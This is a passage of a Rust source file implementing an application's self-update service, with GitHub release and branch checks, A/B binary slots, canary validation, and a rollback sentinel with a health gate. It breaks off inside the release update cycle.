//! Auto-update checks for Xavier releases and silent tracking of the main branch.
//!
//! Includes Blue-Green binary slots (A/B), pre-flight canary sandbox validation,
//! ETXTBSY protection, and autonomous Rollback Sentinel with a 30s Health Gate.

pub mod relaunch;
pub mod sentinel;
pub mod slots;

pub use sentinel::{
    HealthGateDecision, RollbackSentinel, SentinelConfig, SentinelState, SentinelStatus,
};
pub use slots::{BinarySlot, CanaryReport, SlotConfig, SlotManager, SwapMode};

use anyhow::{anyhow, Context, Result};
use flate2::read::GzDecoder;
use serde::{Deserialize, Serialize};
use sha2::{Digest, Sha256};
use std::io::{Cursor, Read};
use std::path::{Path, PathBuf};
use std::time::Duration;
use tracing::{error, info, warn};

/// The API client timeout is too short for a release archive on a slow link.
const ASSET_DOWNLOAD_TIMEOUT: Duration = Duration::from_secs(600);

const DEFAULT_GITHUB_REPO: &str = "southwest-ai-labs/xavier";
const DEFAULT_GITHUB_BRANCH: &str = "main";
const GITHUB_LATEST_RELEASE_URL: &str =
    "https://api.github.com/repos/southwest-ai-labs/xavier/releases/latest";

#[derive(Debug, Clone, Serialize, Deserialize, PartialEq, Eq)]
pub struct MainCommitInfo {
    pub sha: String,
    pub short_sha: String,
    pub title: String,
    pub improvements: Vec<String>,
    pub commit_url: String,
    pub author: String,
    pub date: String,
}

#[derive(Debug, Clone, Serialize, Deserialize, PartialEq, Eq)]
pub struct SilentUpdateReport {
    pub status: String,
    pub applied: bool,
    /// True only when a detached update hook was started and the deploy
    /// outcome is still unconfirmed (#4264): the hook may still fail its
    /// build/install/health gate, so `applied` stays false in that path.
    #[serde(default)]
    pub hook_dispatched: bool,
    pub previous_sha: Option<String>,
    pub current_sha: String,
    pub title: String,
    pub improvements: Vec<String>,
    pub commit_url: String,
    pub notification_sent: bool,
}

#[derive(Debug, Clone)]
pub struct AutoUpdateService {
    client: reqwest::Client,
    current_version: String,
    latest_release_url: String,
    repo: String,
    branch: String,
    slot_manager: Option<SlotManager>,
    sentinel: Option<RollbackSentinel>,
    release_public_key: String,
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize)]
#[serde(tag = "status", rename_all = "snake_case")]
pub enum UpdateStatus {
    UpToDate {
        current_version: String,
        latest_version: String,
    },
    UpdateAvailable {
        current_version: String,
        latest_version: String,
        release_url: String,
    },
    CurrentAhead {
        current_version: String,
        latest_version: String,
    },
}

#[derive(Debug, Clone, Deserialize, PartialEq, Eq)]
pub struct GitHubReleaseAsset {
    pub name: String,
    pub browser_download_url: String,
}

#[derive(Debug, Clone, Deserialize)]
pub struct GitHubRelease {
    pub tag_name: String,
    pub html_url: String,
    #[serde(default)]
    pub body: Option<String>,
    #[serde(default)]
    pub assets: Vec<GitHubReleaseAsset>,
}

#[derive(Debug, Deserialize)]
struct GitHubCommitResp {
    sha: String,
    html_url: Option<String>,
    commit: GitHubCommitInner,
}

#[derive(Debug, Deserialize)]
struct GitHubCommitInner {
    author: Option<GitHubAuthorInner>,
    message: String,
}

#[derive(Debug, Deserialize)]
struct GitHubAuthorInner {
    name: Option<String>,
    date: Option<String>,
}

/// Slots under the data directory; `active_bin` overrides the launched executable.
fn node_slot_manager(active_bin: Option<PathBuf>) -> Result<SlotManager> {
    let base_dir = std::env::var("XAVIER_DATA_DIR")
        .map(PathBuf::from)
        .unwrap_or_else(|_| PathBuf::from(".xavier"));
    let bin_name = if cfg!(windows) {
        "xavier.exe"
    } else {
        "xavier"
    };
    let mgr = SlotManager::new(base_dir, bin_name)?;
    Ok(match active_bin {
        Some(path) => mgr.with_active_bin(path),
        None => mgr,
    })
}

impl AutoUpdateService {
    /// Create a new AutoUpdateService with default settings.
    pub fn new() -> Self {
        Self::with_current_version(env!("CARGO_PKG_VERSION"))
    }

    /// Construct with a specific current version string.
    pub fn with_current_version(version: impl Into<String>) -> Self {
        let client = reqwest::Client::builder()
            .timeout(Duration::from_secs(15))
            .user_agent(concat!("xavier-auto-update/", env!("CARGO_PKG_VERSION")))
            .build()
            .unwrap_or_else(|_| reqwest::Client::new());

        let repo =
            std::env::var("XAVIER_UPDATE_REPO").unwrap_or_else(|_| DEFAULT_GITHUB_REPO.to_string());
        let branch = std::env::var("XAVIER_UPDATE_BRANCH")
            .unwrap_or_else(|_| DEFAULT_GITHUB_BRANCH.to_string());
        let latest_release_url = if repo == DEFAULT_GITHUB_REPO {
            GITHUB_LATEST_RELEASE_URL.to_string()
        } else {
            format!("https://api.github.com/repos/{}/releases/latest", repo)
        };

        Self {
            client,
            current_version: version.into(),
            latest_release_url,
            repo,
            branch,
            slot_manager: None,
            sentinel: None,
            release_public_key: RELEASE_SIGNING_PUBLIC_KEY.to_string(),
        }
    }

    /// Wire Blue-Green SlotManager and RollbackSentinel from environment defaults.
    /// Falls back gracefully without panicking if slot directories cannot be created.
    pub fn with_node_resilience(self) -> Self {
        let sentinel = RollbackSentinel::with_config(SentinelConfig::default());
        // Windows has no symlinked launcher: replace the installed executable itself.
        let active_bin = if cfg!(all(windows, not(test))) {
            std::env::current_exe().ok()
        } else {
            None
        };
        match node_slot_manager(active_bin) {
            Ok(slot_mgr) => self.with_resilience(slot_mgr, sentinel),
            Err(e) => {
                warn!(
                    "AutoUpdateService: Could not initialize SlotManager from env ({}); continuing with sentinel only",
                    e
                );
                let mut svc = self;
                svc.sentinel = Some(sentinel);
                svc
            }
        }
    }

    /// Attach SlotManager and RollbackSentinel for Blue-Green atomic swap and health gating.
    pub fn with_resilience(
        mut self,
        slot_manager: SlotManager,
        sentinel: RollbackSentinel,
    ) -> Self {
        self.slot_manager = Some(slot_manager);
        self.sentinel = Some(sentinel);
        self
    }

    pub fn slot_manager(&self) -> Option<&SlotManager> {
        self.slot_manager.as_ref()
    }

    pub fn sentinel(&self) -> Option<&RollbackSentinel> {
        self.sentinel.as_ref()
    }

    /// Set a custom release URL (e.g. for testing).
    /// Test-only: trust a different checksum signing key.
    #[cfg(test)]
    fn with_release_public_key(mut self, key: impl Into<String>) -> Self {
        self.release_public_key = key.into();
        self
    }

    pub fn with_latest_release_url(mut self, url: impl Into<String>) -> Self {
        self.latest_release_url = url.into();
        self
    }

    /// Configure repository and branch for tracking main.
    pub fn with_repo_and_branch(
        mut self,
        repo: impl Into<String>,
        branch: impl Into<String>,
    ) -> Self {
        self.repo = repo.into();
        self.branch = branch.into();
        self
    }

    /// Query GitHub releases for the latest release payload (including assets).
    pub async fn fetch_latest_release(&self) -> Result<GitHubRelease> {
        self.client
            .get(&self.latest_release_url)
            .header("Accept", "application/vnd.github+json")
            .send()
            .await
            .context("Failed to query GitHub releases")?
            .error_for_status()
            .context("GitHub release check returned an error")?
            .json()
            .await
            .context("Failed to parse GitHub release response")
    }

    /// Query GitHub releases for a new semver version tag.
    pub async fn check_for_updates(&self) -> Result<UpdateStatus> {
        let release = self.fetch_latest_release().await?;
        Ok(self.compare_versions_with_url(&release.tag_name, release.html_url))
    }

    /// Compare versions without a release URL.
    pub fn compare_versions(&self, latest_version: &str) -> UpdateStatus {
        self.compare_versions_with_url(latest_version, String::new())
    }

    fn compare_versions_with_url(&self, latest_version: &str, release_url: String) -> UpdateStatus {
        let current_normalized = normalize_version(&self.current_version);
        let latest_normalized = normalize_version(latest_version);

        match compare_version_parts(&current_normalized, &latest_normalized) {
            std::cmp::Ordering::Less => UpdateStatus::UpdateAvailable {
                current_version: self.current_version.clone(),
                latest_version: latest_version.to_string(),
                release_url,
            },
            std::cmp::Ordering::Equal => UpdateStatus::UpToDate {
                current_version: self.current_version.clone(),
                latest_version: latest_version.to_string(),
            },
            std::cmp::Ordering::Greater => UpdateStatus::CurrentAhead {
                current_version: self.current_version.clone(),
                latest_version: latest_version.to_string(),
            },
        }
    }

    /// Listen to the main branch of the repository and extract recent improvements.
    pub async fn check_main_branch(&self) -> Result<Option<MainCommitInfo>> {
        let url = format!(
            "https://api.github.com/repos/{}/commits/{}",
            self.repo, self.branch
        );

        let resp_result = self
            .client
            .get(&url)
            .header("Accept", "application/vnd.github+json")
            .send()
            .await;

        let commit_info = match resp_result {
            Ok(resp) if resp.status().is_success() => {
                let parsed: GitHubCommitResp = resp
                    .json()
                    .await
                    .context("Failed to parse GitHub commit response")?;

                let sha = parsed.sha;
                let short_sha = if sha.len() >= 7 {
                    sha[..7].to_string()
                } else {
                    sha.clone()
                };
                let (title, improvements) = parse_improvements(&parsed.commit.message);
                let commit_url = parsed
                    .html_url
                    .unwrap_or_else(|| format!("https://github.com/{}/commit/{}", self.repo, sha));
                let author = parsed
                    .commit
                    .author
                    .as_ref()
                    .and_then(|a| a.name.clone())
                    .unwrap_or_else(|| "SWAL Team".to_string());
                let date = parsed
                    .commit
                    .author
                    .as_ref()
                    .and_then(|a| a.date.clone())
                    .unwrap_or_default();

                MainCommitInfo {
                    sha,
                    short_sha,
                    title,
                    improvements,
                    commit_url,
                    author,
                    date,
                }
            }
            _ => {
                // Fallback to local git CLI if GitHub API cannot be reached or is rate-limited
                if let Some(info) = check_local_git_head(&self.repo) {
                    info
                } else {
                    return Ok(None);
                }
            }
        };

        let last_known = get_last_known_sha();
        if let Some(known) = &last_known {
            if known.trim() == commit_info.sha.trim() {
                return Ok(None);
            }
        }

        Ok(Some(commit_info))
    }

    /// Defence-in-depth probation guard for apply entry points (#4264 H2b):
    /// returns a suppressed report when the sentinel is InProbation (a new
    /// update must not overwrite the last-good slot mid-probation) or when
    /// the sentinel state file is unreadable/corrupt (fail closed, never
    /// silently assume Idle). `None` means clear to proceed. Services
    /// built without a sentinel (legacy tests) have no state to consult.
    /// Truthful suppressed report for lock contention (#4264 H2b): another
    /// apply (periodic tick or manual endpoint) is already in flight.
    fn update_in_progress_report(&self) -> SilentUpdateReport {
        let last_sha = get_last_known_sha();
        SilentUpdateReport {
            status: "update_in_progress".to_string(),
            applied: false,
            hook_dispatched: false,
            previous_sha: last_sha.clone(),
            current_sha: last_sha.unwrap_or_default(),
            title: "Otra actualización ya está en curso; esta solicitud fue suprimida".to_string(),
            improvements: vec![],
            commit_url: String::new(),
            notification_sent: false,
        }
    }

    /// Delegate to the sentinel's cross-process apply lock. `None` when
    /// this service has no sentinel (legacy constructions) or when the
    /// lock is contended; the returned guard must be held for the whole
    /// check→arm→swap→launch critical section.
    fn try_acquire_apply_lock(&self) -> Result<Option<sentinel::ApplyLock>> {
        match &self.sentinel {
            Some(sentinel) => sentinel.try_acquire_apply_lock(),
            None => Ok(None),
        }
    }

    fn probation_suppression_report(&self) -> Option<SilentUpdateReport> {
        let sentinel = self.sentinel.as_ref()?;
        // Interrupted-cancel disarm first (#4264 M-3): an Idle intent with
        // the candidate slot still active must be rolled back to backup
        // before any new update decision. Failure to disarm suppresses
        // fail-closed; the startup gate retries the same disarm.
        if let Some(slot_mgr) = &self.slot_manager {
            match sentinel.disarm_interrupted_cancel(slot_mgr) {
                Ok(true) => {
                    info!(
                        "AutoUpdateService: Interrupted cancel disarmed to backup slot before update decision"
                    );
                }
                Ok(false) => {
                    // #4264 L-2: fingerprint present but disarm could not
                    // run (e.g. backup binary missing) must suppress
                    // fail-closed — never fall through as if plain Idle.
                    // No fingerprint at all proceeds normally below.
                    if sentinel.interrupted_cancel_fingerprint(slot_mgr) {
                        error!(
                            "AutoUpdateService: Interrupted-cancel fingerprint present but disarm not possible (backup slot missing/unusable); suppressing update start"
                        );
                        let state = sentinel.load_state();
                        let last_sha = get_last_known_sha();
                        return Some(SilentUpdateReport {
                            status: "state_unreadable".to_string(),
                            applied: false,
                            hook_dispatched: false,
                            previous_sha: Some(state.previous_sha.clone())
                                .filter(|s| !s.is_empty()),
                            current_sha: last_sha.unwrap_or_default(),
                            title: "Cancelación interrumpida sin backup restaurable; actualización suprimida"
                                .to_string(),
                            improvements: vec![],
                            commit_url: String::new(),
                            notification_sent: false,
                        });
                    }
                }
                Err(e) => {
                    error!(
                        "AutoUpdateService: FAILED to disarm interrupted cancel, suppressing update start: {e:#}"
                    );
                    let state = sentinel.load_state();
                    let last_sha = get_last_known_sha();
                    return Some(SilentUpdateReport {
                        status: "probation_pending".to_string(),
                        applied: false,
                        hook_dispatched: false,
                        previous_sha: Some(state.previous_sha.clone()).filter(|s| !s.is_empty()),
                        current_sha: last_sha.unwrap_or_default(),
                        title: format!(
                            "Actualización en probation: candidata {} aún no confirmada",
                            state.candidate_sha
                        ),
                        improvements: vec![],
                        commit_url: String::new(),
                        notification_sent: false,
                    });
                }
            }
        }
        match sentinel.load_state_checked() {
            Err(e) => {
                error!(
                    "AutoUpdateService: sentinel state unreadable, suppressing update start: {e:#}"
                );
                let last_sha = get_last_known_sha();
                Some(SilentUpdateReport {
                    status: "state_unreadable".to_string(),
                    applied: false,
                    hook_dispatched: false,
                    previous_sha: last_sha.clone(),
                    current_sha: last_sha.unwrap_or_default(),
                    title:
                        "Estado del supervisor de actualizaciones ilegible; actualización suprimida"
                            .to_string(),
                    improvements: vec![],
                    commit_url: String::new(),
                    notification_sent: false,
                })
            }
            Ok(state) if state.status == SentinelStatus::InProbation => {
                warn!(
                    "AutoUpdateService: update start suppressed (candidate {} still in probation)",
                    state.candidate_sha
                );
                let last_sha = get_last_known_sha();
                Some(SilentUpdateReport {
                    status: "probation_pending".to_string(),
                    applied: false,
                    hook_dispatched: false,
                    previous_sha: Some(state.previous_sha.clone()).filter(|s| !s.is_empty()),
                    current_sha: last_sha.unwrap_or_default(),
                    title: format!(
                        "Actualización en probation: candidata {} aún no confirmada",
                        state.candidate_sha
                    ),
                    improvements: vec![],
                    commit_url: String::new(),
                    notification_sent: false,
                })
            }
            Ok(_) => None,
        }
    }

    /// Silently apply the update and dispatch a notification via Xavier's notification system.
    pub async fn apply_silent_update(&self, commit: &MainCommitInfo) -> Result<SilentUpdateReport> {
        // #4264 H2b: serialize applyers cross-process before the
        // authoritative guard, and hold the lock through arm+swap+launch
        // (and any launch-failure restore) until this function returns.
        // Contention suppresses truthfully with no side effects.
        let _apply_lock = match self.try_acquire_apply_lock() {
            Ok(lock) => lock,
            Err(e) => {
                error!("AutoUpdateService: FAILED to acquire apply lock, suppressing update start: {e:#}");
                let last_sha = get_last_known_sha();
                return Ok(SilentUpdateReport {
                    status: "state_unreadable".to_string(),
                    applied: false,
                    hook_dispatched: false,
                    previous_sha: last_sha.clone(),
                    current_sha: last_sha.unwrap_or_default(),
                    title: "No se pudo adquirir el lock de actualización; actualización suprimida"
                        .to_string(),
                    improvements: vec![],
                    commit_url: String::new(),
                    notification_sent: false,
                });
            }
        };
        if self.sentinel.is_some() && _apply_lock.is_none() {
            return Ok(self.update_in_progress_report());
        }
        if let Some(suppressed) = self.probation_suppression_report() {
            return Ok(suppressed);
        }
        let previous_sha = get_last_known_sha();
        let hook_cmd = std::env::var("XAVIER_UPDATE_HOOK").ok();
        let has_hook = hook_cmd.is_some();

        // M2 (#4264): validate the hook (tokenization, resolvable program,
        // exec bit) BEFORE any slot swap or Sentinel probation is armed.
        // A hook that cannot start must not consume a slot swap on every
        // retry tick, overwriting the binary a rollback would restore.
        update_hook_preflight(hook_cmd.as_deref())?;

        // If a staged candidate path is configured, pre-flight canary, slot seeding,
        // Sentinel probation, and atomic swap are mandatory (never mark applied on failure).
        let cand_env = std::env::var("XAVIER_UPDATE_CANDIDATE_PATH")
            .ok()
            .map(|s| s.trim().to_string())
            .filter(|s| !s.is_empty());

        let mut candidate_staged = false;
        if let Some(cand_path_str) = cand_env {
            let (Some(slot_mgr), Some(sentinel)) = (&self.slot_manager, &self.sentinel) else {
                return Err(anyhow!(
                    "XAVIER_UPDATE_CANDIDATE_PATH is set, but update slots and rollback sentinel are not initialized"
                ));
            };
            let cand_path = PathBuf::from(&cand_path_str);
            if !cand_path.exists() {
                return Err(anyhow!(
                    "Update candidate binary does not exist at {:?}",
                    cand_path
                ));
            }

            info!(
                "AutoUpdateService: Verifying pre-flight canary in sandbox for {:?}",
                cand_path
            );
            let canary = slot_mgr.verify_binary_preflight(
                &cand_path,
                &["--version"],
                Duration::from_secs(5),
            )?;
            info!(
                "AutoUpdateService: Canary pre-flight PASSED in {}ms",
                canary.duration_ms
            );

            slot_mgr.seed_active_slot_if_missing(None)?;
            let cand_slot = slot_mgr.candidate_slot()?;
            let active_slot = slot_mgr.detect_active_slot()?;

            // Defence in depth (#4264 H2b): re-check immediately before
            // arming probation in case a probation appeared despite the
            // apply lock (stale-steal race). Nothing has been swapped yet.
            if let Some(suppressed) = self.probation_suppression_report() {
                return Ok(suppressed);
            }

            // Arm Sentinel in probation. Argument order matches
            // SentinelState semantics: active_slot is the candidate slot
            // after the swap, backup_slot is the previous slot the health
            // gate rolls back to.
            sentinel.start_probation(
                &commit.sha,
                previous_sha.as_deref().unwrap_or("unknown"),
                cand_slot.as_str(),
                active_slot.as_str(),
            )?;

            // Atomic swap to candidate slot
            if let Err(err) = slot_mgr.atomic_swap(&cand_path, cand_slot) {
                if let Err(restore_err) = sentinel.cancel_probation(
                    slot_mgr,
                    &format!("candidate atomic swap failed after probation armed: {err}"),
                ) {
                    error!(
                        "AutoUpdateService: FAILED to cancel probation after candidate swap failure: {restore_err:#}"
                    );
                }
                return Err(err);
            }
            candidate_staged = true;
            info!(
                "AutoUpdateService: Atomic swap completed into slot {:?}",
                cand_slot
            );
        }

        // If a custom update hook is defined, run it safely in background (SEC-03).
        // The hook is what installs and restarts the daemon, so a hook that cannot
        // even start means the update did not happen: fail before recording the SHA
        // instead of leaving the node on the old binary and never retrying.
        if let Err(err) = run_update_hook_or_fail(hook_cmd, Some(commit.sha.as_str())) {
            // #4264 H1: metadata pre-flight cannot catch every launch
            // failure (missing shebang interpreter, exec bit removed after
            // pre-flight). If a candidate was already swapped and probation
            // armed, restore the pre-launch state before returning so the
            // next tick cannot overwrite the rollback slot: cancel the
            // probation without failure punishment and point the active
            // slot back at the previous binary.
            if candidate_staged {
                if let (Some(slot_mgr), Some(sentinel)) = (&self.slot_manager, &self.sentinel) {
                    if let Err(restore_err) = sentinel.cancel_probation(
                        slot_mgr,
                        &format!("update hook launch failed after slot swap: {err}"),
                    ) {
                        error!(
                            "AutoUpdateService: FAILED to restore pre-launch state after hook launch failure ({err}): {restore_err}; sentinel status after failed restore: {} (probation remains armed only if still InProbation)",
                            match sentinel.load_state_checked() {
                                Ok(s) => format!("{:?}", s.status),
                                Err(e) => format!("unknown ({e:#})"),
                            }
                        );
                    }
                }
            }
            warn!("AutoUpdateService: {err}");
            return Err(err);
        }

        if has_hook {
            // Record the SHA as soon as the hook is known to have started:
            // the hook is detached and may stop this service before the
            // report below is consumed, which would make the startup check
            // deploy the same SHA again. This is only an anti-redispatch
            // guard while the detached deploy runs — it is NOT confirmation
            // that the deploy succeeded. Post-start confirmation (hook
            // reports success after its health gate) is the deploy script's
            // side of #4264; until then the report must never claim applied.
            // A failed write is logged loudly but does not fail the dispatch
            // retroactively (#4264 M1).
            if let Err(e) = save_last_known_sha(&commit.sha) {
                error!(
                    "AutoUpdateService: hook dispatched for {} but recording the anti-redispatch SHA failed: {e:#}",
                    commit.short_sha
                );
            }
            // The detached hook installs and restarts the daemon outside this
            // process: its build/install/health-gate outcome is unknowable
            // here. Report dispatched, never applied, and send no success
            // notification — the deploy hook notifies after its own gate.
            info!(
                "AutoUpdateService: Update hook dispatched for {} (detached deploy in flight; outcome unconfirmed)",
                commit.short_sha
            );
            return Ok(SilentUpdateReport {
                status: "hook_dispatched".to_string(),
                applied: false,
                hook_dispatched: true,
                previous_sha,
                current_sha: commit.sha.clone(),
                title: commit.title.clone(),
                improvements: commit.improvements.clone(),
                commit_url: commit.commit_url.clone(),
                notification_sent: false,
            });
        }

        if candidate_staged {
            // Candidate swapped into its slot and probation armed, but no
            // hook will install/restart into it: like release mode, this is
            // staged, not applied. The startup health gate commits (and
            // only then records the SHA). No success notification yet.
            info!(
                "AutoUpdateService: Candidate {} staged in probation without a hook; outcome unconfirmed until the startup health gate",
                commit.short_sha
            );
            return Ok(SilentUpdateReport {
                status: "staged_probation".to_string(),
                applied: false,
                hook_dispatched: false,
                previous_sha,
                current_sha: commit.sha.clone(),
                title: commit.title.clone(),
                improvements: commit.improvements.clone(),
                commit_url: commit.commit_url.clone(),
                notification_sent: false,
            });
        }

        // No hook and no candidate mechanism: nothing was installed, so
        // never report applied or send a success notification. The SHA is
        // deliberately NOT recorded: with no mechanism to apply it,
        // recording it would suppress detection of this commit forever
        // while claiming (implicitly) that it was handled.
        warn!(
            "AutoUpdateService: Detected commit {} on {} but XAVIER_UPDATE_HOOK is not configured and no candidate was staged; nothing installed",
            commit.short_sha, self.branch
        );
        Ok(SilentUpdateReport {
            status: "detected_no_hook".to_string(),
            applied: false,
            hook_dispatched: false,
            previous_sha,
            current_sha: commit.sha.clone(),
            title: commit.title.clone(),
            improvements: commit.improvements.clone(),
            commit_url: commit.commit_url.clone(),
            notification_sent: false,
        })
    }

    /// Executes an immediate startup check without waiting for the periodic cycle.
    ///
    /// 1. Inspects Sentinel state for any pending probation (e.g. node restarted into candidate binary).
    ///    Runs the 30-second Health Gate immediately. If healthy -> commits and notifies;
    ///    if unhealthy -> rolls back autonomously without re-running the update cycle.
    /// 2. Verifies Sentinel quarantine: if active, suppresses update checks during cooldown.
    /// 3. If clear, immediately queries main branch / releases for pending updates.
    pub async fn run_startup_check(&self) -> Result<SilentUpdateReport> {
        // 1. Check Sentinel quarantine
        if let Some(sentinel) = &self.sentinel {
            if sentinel.is_quarantined() {
                warn!("AutoUpdateService: Update check skipped due to active Sentinel quarantine cooldown");
                let last_sha = get_last_known_sha();
                return Ok(SilentUpdateReport {
                    status: "quarantined".to_string(),
                    applied: false,
                    hook_dispatched: false,
                    previous_sha: last_sha.clone(),
                    current_sha: last_sha.unwrap_or_default(),
                    title: "Actualizaciones suspendidas por cuarentena de fallos".to_string(),
                    improvements: vec![],
                    commit_url: String::new(),
                    notification_sent: false,
                });
            }

            // 2. Check if a newly restarted binary is in probation (30s health gate)
            let state = sentinel.load_state();
            if state.status == SentinelStatus::InProbation {
                info!(
                    "AutoUpdateService: Startup check detected candidate {} in probation. Executing Health Gate...",
                    state.candidate_sha
                );
                if let Some(slot_mgr) = &self.slot_manager {
                    let port = resolve_sentinel_health_port();
                    let health_url = format!("http://127.0.0.1:{}/health", port);
                    let client = self.client.clone();

                    // #4264 H2: HTTP health alone must not commit — the
                    // running process must also be identified as the
                    // candidate (see candidate_identity_confirmed).
                    let identity = {
                        let candidate_sha = state.candidate_sha.clone();
                        let previous_sha = state.previous_sha.clone();
                        let candidate_slot_name = state.active_slot.clone();
                        let current_version = self.current_version.clone();
                        move || {
                            candidate_identity_confirmed(
                                slot_mgr,
                                &candidate_sha,
                                &previous_sha,
                                &candidate_slot_name,
                                &current_version,
                            )
                        }
                    };
                    let decision = sentinel
                        .supervise_health_gate(
                            slot_mgr,
                            || {
                                let url = health_url.clone();
                                let cl = client.clone();
                                async move {
                                    match cl.get(&url).send().await {
                                        Ok(resp) => Ok(resp.status().is_success()),
                                        Err(e) => Err(anyhow!("Health probe failed: {}", e)),
                                    }
                                }
                            },
                            identity,
                        )
                        .await?;

                    match decision {
                        HealthGateDecision::Committed { sha } => {
                            info!("AutoUpdateService: Candidate {} committed at startup!", sha);
                            let pending = take_pending_release_meta(Some(slot_mgr), &sha);
                            let previous_sha = pending
                                .as_ref()
                                .map(|m| m.previous_version.clone())
                                .or_else(|| {
                                    (!state.previous_sha.is_empty())
                                        .then(|| state.previous_sha.clone())
                                })
                                .or_else(get_last_known_sha);

                            let notif_title = pending
                                .as_ref()
                                .map(|m| m.title.clone())
                                .unwrap_or_else(|| format!("Xavier actualizado ({})", sha));
                            let body = pending
                                .as_ref()
                                .map(|m| m.body.clone())
                                .unwrap_or_else(|| {
                                    format!(
                                        "La actualización {} superó el Health Gate y quedó confirmada.",
                                        sha
                                    )
                                });
                            let improvements = pending
                                .as_ref()
                                .map(|m| m.improvements.clone())
                                .unwrap_or_default();
                            let commit_url = pending
                                .as_ref()
                                .map(|m| m.release_url.clone())
                                .unwrap_or_default();

                            send_desktop_notification(&notif_title, &body);
                            let notification_sent = match crate::notifications::NOTIFICATIONS
                                .notify(
                                    crate::notifications::IslandId::System,
                                    &notif_title,
                                    &body,
                                    "success",
                                )
                                .await
                            {
                                Ok(_) => true,
                                Err(e) => {
                                    warn!(
                                        "Failed to dispatch committed update notification: {}",
                                        e
                                    );
                                    false
                                }
                            };

                            // The health gate (plus identity) really did
                            // pass, so the report stays applied; a failed
                            // SHA write is logged loudly (#4264 M1) rather
                            // than silently swallowed or retroactively
                            // downgrading a verified commit.
                            if let Err(e) = save_last_known_sha(&sha) {
                                error!(
                                    "AutoUpdateService: candidate {sha} committed but recording the last-known SHA failed: {e:#}"
                                );
                            }

                            return Ok(SilentUpdateReport {
                                status: "updated".to_string(),
                                applied: true,
                                hook_dispatched: false,
                                previous_sha,
                                current_sha: sha,
                                title: notif_title,
                                improvements,
                                commit_url,
                                notification_sent,
                            });
                        }
                        HealthGateDecision::RolledBack {
                            sha,
                            target_slot,
                            reason,
                        } => {
                            warn!(
                                "AutoUpdateService: Candidate {} rolled back to {}! Reason: {}",
                                sha, target_slot, reason
                            );
                            clear_pending_release_meta(Some(slot_mgr));
                            self.notify_recorded_failure().await;
                            return Ok(SilentUpdateReport {
                                status: "rolled_back".to_string(),
                                applied: false,
                                hook_dispatched: false,
                                previous_sha: Some(sha),
                                current_sha: state.previous_sha.clone(),
                                title: format!(
                                    "Rollback ejecutado hacia {}: {}",
                                    target_slot, reason
                                ),
                                improvements: vec![],
                                commit_url: String::new(),
                                notification_sent: false,
                            });
                        }
                        HealthGateDecision::Quarantined {
                            consecutive_failures,
                            until_secs: _,
                            reason,
                        } => {
                            warn!(
                                "AutoUpdateService: Candidate entered quarantine after {} consecutive failures: {}",
                                consecutive_failures, reason
                            );
                            clear_pending_release_meta(Some(slot_mgr));
                            self.notify_recorded_failure().await;
                            return Ok(SilentUpdateReport {
                                status: "quarantined".to_string(),
                                applied: false,
                                hook_dispatched: false,
                                previous_sha: Some(state.candidate_sha.clone()),
                                current_sha: state.previous_sha.clone(),
                                title: format!(
                                    "Actualizaciones en cuarentena tras {} fallos: {}",
                                    consecutive_failures, reason
                                ),
                                improvements: vec![],
                                commit_url: String::new(),
                                notification_sent: false,
                            });
                        }
                        HealthGateDecision::Skipped => {}
                    }
                }
            }
        }

        // 3. Immediately run silent update cycle
        self.run_silent_update_cycle().await
    }

    /// Execute a full cycle: check main, apply update if present, and notify.
    pub async fn run_silent_update_cycle(&self) -> Result<SilentUpdateReport> {
        // If Sentinel is in active quarantine, abort cycle early
        if let Some(sentinel) = &self.sentinel {
            if sentinel.is_quarantined() {
                warn!("AutoUpdateService: Silent update cycle suppressed (quarantine active)");
                let last_sha = get_last_known_sha();
                return Ok(SilentUpdateReport {
                    status: "quarantined".to_string(),
                    applied: false,
                    hook_dispatched: false,
                    previous_sha: last_sha.clone(),
                    current_sha: last_sha.unwrap_or_default(),
                    title: "Actualizaciones en pausa por fallas previas (quarantine activo)"
                        .to_string(),
                    improvements: vec![],
                    commit_url: format!("https://github.com/{}/tree/{}", self.repo, self.branch),
                    notification_sent: false,
                });
            }
        }

        // #4264 H2b: while a candidate is InProbation (or the sentinel
        // state is unreadable), a periodic tick must not start a new
        // update — detect_active_slot() would return the candidate slot,
        // so another swap would overwrite the previous (last-good) slot
        // and record the unverified candidate as backup. The startup
        // check supervises probation; the cycle is a no-op.
        if let Some(suppressed) = self.probation_suppression_report() {
            return Ok(suppressed);
        }

        if self.should_use_release_mode() {
            return self.run_release_update_cycle().await;
        }

        let last_sha = get_last_known_sha();

        match self.check_main_branch().await {
            Ok(Some(commit)) => self.apply_silent_update(&commit).await,
            Ok(None) => Ok(SilentUpdateReport {
                status: "up_to_date".to_string(),
                applied: false,
                hook_dispatched: false,
                previous_sha: last_sha.clone(),
                current_sha: last_sha.unwrap_or_default(),
                title: "Sistema al día".to_string(),
                improvements: vec![],
                commit_url: format!("https://github.com/{}/tree/{}", self.repo, self.branch),
                notification_sent: false,
            }),
            Err(e) => Err(e),
        }
    }

    /// Determines whether Modalidad B (GitHub Releases binary updater) should be used.
    /// Activated when `XAVIER_UPDATE_MODE=release`, or automatically when running outside
    /// a local git checkout without `XAVIER_UPDATE_HOOK`.
    pub fn should_use_release_mode(&self) -> bool {
        if let Ok(mode) = std::env::var("XAVIER_UPDATE_MODE") {
            let m = mode.trim().to_ascii_lowercase();
            if m == "release" {
                return true;
            }
            if m == "git" {
                return false;
            }
        }
        !Path::new(".git").exists() && std::env::var("XAVIER_UPDATE_HOOK").is_err()
    }

    /// Modalidad B: check latest GitHub Release, download + verify SHA-256 (fail-closed),
    /// stage + canary pre-flight + atomic swap via SlotManager, arm RollbackSentinel,
    /// notify user, and trigger controlled restart.
    pub async fn run_release_update_cycle(&self) -> Result<SilentUpdateReport> {
        // #4264 H2b defence in depth: same probation/state guard as the
        // git entry point, checked here too so direct release-cycle
        // callers cannot bypass it (startup supervision is unaffected).
        if let Some(suppressed) = self.probation_suppression_report() {
            return Ok(suppressed);
        }
        let release = self.fetch_latest_release().await?;
        match self.compare_versions_with_url(&release.tag_name, release.html_url.clone()) {
            UpdateStatus::UpdateAvailable { .. } => {
                let result = self.apply_release_update(&release).await;
                if let Err(e) = &result {
                    self.notify_once(
                        &format!("failed:{}", release.tag_name),
                        &format!("No se pudo actualizar Xavier a {}", release.tag_name),
                        &format!(
                            "Sigues en la versión {}.\nMotivo: {e:#}\n\nNotas del release: {}",
                            self.current_version, release.html_url
                        ),
                        "error",
                    )
                    .await;
                }
                result
            }
            UpdateStatus::UpToDate {
                current_version, ..
            }
            | UpdateStatus::CurrentAhead {
                current_version, ..
            } => Ok(SilentUpdateReport {
                status: "up_to_date".to_string(),
                applied: false,
                hook_dispatched: false,
